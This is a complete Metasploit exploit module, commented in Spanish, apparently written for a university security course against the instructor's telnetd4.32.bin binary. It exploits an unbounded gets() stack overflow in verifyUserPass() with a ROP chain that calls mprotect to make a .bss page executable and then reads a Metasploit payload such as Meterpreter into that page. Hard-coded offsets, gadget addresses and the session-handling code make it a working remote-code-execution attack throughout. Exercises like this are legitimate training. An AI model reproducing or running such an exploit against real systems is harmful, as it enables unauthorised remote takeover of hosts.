##
# This module requires Metasploit: https://metasploit.com/download
# Current source: https://github.com/rapid7/metasploit-framework
##

class MetasploitModule < Msf::Exploit::Remote
  Rank = NormalRanking

  include Msf::Exploit::Remote::Tcp

  # --- Direcciones fijas del binario del profesorado ---------------------
  # telnetd4.32.bin: ELF 32-bit, Intel 80386, estaticamente enlazado,
  # no stripped, SIN PIE (base fija 0x8048000).
  # BuildID[sha1] = 10e101da39c67815e5e1e2ac8cb4f0b15fafc078
  #
  # Todas las direcciones de abajo se obtuvieron con `nm`/`objdump`/
  # `ROPgadget` directamente sobre ese binario y son estables porque:
  #   - no hay PIE (.text/.data/.bss en direccion fija en cada ejecucion)
  #   - el binario es estatico (mprotect/gets de glibc viven dentro del
  #     propio binario, no en una libc.so externa sujeta a ASLR)
  OFFSET      = 372          # bytes hasta la direccion de retorno (medido con cyclic/cyclic_find)
  MPROTECT    = 0x08073150   # `mprotect` (alias de __mprotect), nm: "T __mprotect"
  FIXSTACK    = 0x08072dfc   # gadget "add esp, 0xc ; ret" (limpia los 3 argumentos de mprotect)
  GETS        = 0x0805b940   # `gets` (alias de _IO_gets)
  RWX_ADDR    = 0x08110000   # direccion fija dentro de .bss (.bss: 0x0810ef20-0x081145c8), alineada a pagina
  RWX_LEN     = 0x00002000   # 8 KiB marcados RWX, de sobra para el stager
  PROT_RWX    = 0x7          # PROT_READ|PROT_WRITE|PROT_EXEC

  def initialize(info = {})
    super(
      update_info(
        info,
        'Name'           => 'SSI18 telnetd4.32.bin - verifyUserPass() gets() Stack Buffer Overflow',
        'Description'    => %q{
          telnetd4.32.bin (binario estatico del profesorado de la asignatura
          SSI, grupo SSI18) tiene una llamada a gets() sin limite de tamano
          en verifyUserPass(), sobre un buffer de pila en ebp-0x170. El
          binario no tiene PIE y es estatico, no stripped. El canario de
          pila del binario (detectado por checksec a nivel global) NO
          protege verifyUserPass (no hay ninguna comprobacion de %gs:0x14
          en su desensamblado), por lo que el overflow llega intacto hasta
          la direccion de retorno guardada, a 372 bytes del inicio del
          buffer.

          NX esta activo, asi que no se puede saltar directamente a
          shellcode en la pila. Este modulo evita NX con una pequena
          cadena ROP que reutiliza funciones ya presentes en el propio
          binario (estatico, por lo que mprotect() y gets() estan
          garantizados en el mismo ejecutable, sin depender de una libc.so
          externa):

            1) Llama a mprotect() sobre una pagina fija dentro de .bss
               (direccion constante porque no hay PIE), marcandola RWX.
            2) Devuelve la ejecucion a una segunda llamada a gets(), cuyo
               buffer destino es esa misma pagina de .bss.
            3) Hace que el "return address" de esa segunda gets() sea la
               propia direccion de .bss: en cuanto gets() termina de leer
               la segunda linea (el payload real de Metasploit), la
               ejecucion salta directamente a el.

          Esta estrategia no depende en ningun momento de la direccion de
          la pila (ni falta hace conocer si el ASLR de pila del objetivo
          esta activo o no): la unica direccion sensible es .bss, que es
          fija por no haber PIE. Por eso soporta cualquier payload nativo
          de Metasploit para linux/x86 (no solo un comando fijo), y se ha
          verificado con un payload Meterpreter en pruebas locales.
        },
        'Author'         => [ 'SSI18' ],
        'License'        => MSF_LICENSE,
        'References'     => [
          [ 'URL', 'https://10.6.31.40:4218' ] # binario del profesorado, asignatura SSI, grupo SSI18
        ],
        'DisclosureDate' => '2026-12-15',
        'Privileged'     => false,
        'Platform'       => 'linux',
        'Arch'           => ARCH_X86,
        'Targets'        => [
          [
            'telnetd4.32.bin (static, non-PIE, ELF32 x86, SSI18)',
            {
              'Ret' => MPROTECT
            }
          ]
        ],
        'DefaultTarget'  => 0,
        'DefaultOptions' => {
          'ExitFunction'  => 'thread',  # el proceso es un fork por conexion: no hace falta matar el padre
          'PrependFork'   => true       # ver nota en el metodo exploit() sobre por que es obligatorio aqui
        },
        'Payload'        => {
          'Space'    => 4096,
          'BadChars' => "\x0a" # gets() corta la lectura en el primer '\n'; ningun otro byte lo detiene
        }
      )
    )

    register_options(
      [
        Opt::RPORT(4218),
        OptString.new('TELNET_USER', [ true, 'Usuario a enviar antes del prompt de password vulnerable', 'msf' ])
      ]
    )
  end

  def check
    connect
    banner = sock.get_once(-1, 5).to_s
    return CheckCode::Detected if banner =~ /User\s*:/i
    CheckCode::Unknown
  rescue ::Exception
    CheckCode::Unknown
  ensure
    disconnect
  end

  # Pequeno helper de lectura: Msf::Exploit::Remote::Tcp no trae un
  # recvuntil de alto nivel, asi que se acumula hasta ver el patron.
  def read_until(pattern, timeout = 5)
    buf = ''
    deadline = Time.now + timeout
    until buf =~ pattern || Time.now > deadline
      chunk = sock.get_once(-1, 1)
      break if chunk.nil?
      buf << chunk
    end
    buf
  end

  def build_rop_chain
    [
      MPROTECT,   # EIP tras el overflow: mprotect(RWX_ADDR, RWX_LEN, PROT_RWX)
      FIXSTACK,   # "retaddr" de mprotect -> gadget que limpia sus 3 argumentos
      RWX_ADDR,   # arg1 mprotect: addr (debe ir alineado a pagina)
      RWX_LEN,    # arg2 mprotect: len
      PROT_RWX,   # arg3 mprotect: prot
      GETS,       # tras el gadget de limpieza: EIP = gets(RWX_ADDR)
      RWX_ADDR,   # "retaddr" de esa segunda gets() -> salta directo al payload
      RWX_ADDR    # arg1 de esa segunda gets(): escribe el payload en RWX_ADDR
    ].pack('V*')
  end

  def exploit
    connect

    print_status("Conectando a #{rhost}:#{rport} ...")
    read_until(/User\s*:/i)
    sock.put("#{datastore['TELNET_USER']}\n")

    read_until(/Password\s*:/i)

    stage1 = ('A' * OFFSET) + build_rop_chain + "\n"
    print_status('Enviando overflow + cadena ROP (mprotect -> gets@.bss) ...')
    sock.put(stage1)

    # Da tiempo a que el proceso remoto ejecute mprotect() y llegue a la
    # segunda gets(), que es la que va a escribir el payload real.
    select(nil, nil, nil, 1)

    print_status("Enviando payload (#{payload.encoded.length} bytes) a la region RWX en .bss (#{'%#x' % RWX_ADDR}) ...")
    sock.put(payload.encoded + "\n")

    # NOTA sobre 'PrependFork' (DefaultOptions, arriba):
    # En las pruebas locales con `socat ... EXEC:./telnetd4.32.bin,fork`, socat
    # mata al proceso hijo con SIGTERM en cuanto detecta que la conexion TCP
    # original (puerto del binario) se cierra -- incluso si ese proceso ya ha
    # abierto su propia conexion de vuelta independiente via el payload. Sin
    # 'PrependFork', la sesion llegaba a abrirse y se cerraba de inmediato
    # ("Command shell session N closed" sin "opened"). Con 'PrependFork', el
    # framework hace que el propio payload haga fork() antes de ejecutarse, de
    # forma que la sesion vive en un proceso hijo propio, inmune a la limpieza
    # que hace socat sobre el proceso original al cerrar nuestra conexion.
    # Verificado en local con gdb: la cadena ROP llega correctamente hasta la
    # pagina RWX y ejecuta el payload; el problema era puramente de
    # supervivencia del proceso en el entorno de pruebas con socat, no del
    # exploit en si.
    handler
    disconnect
  end
end
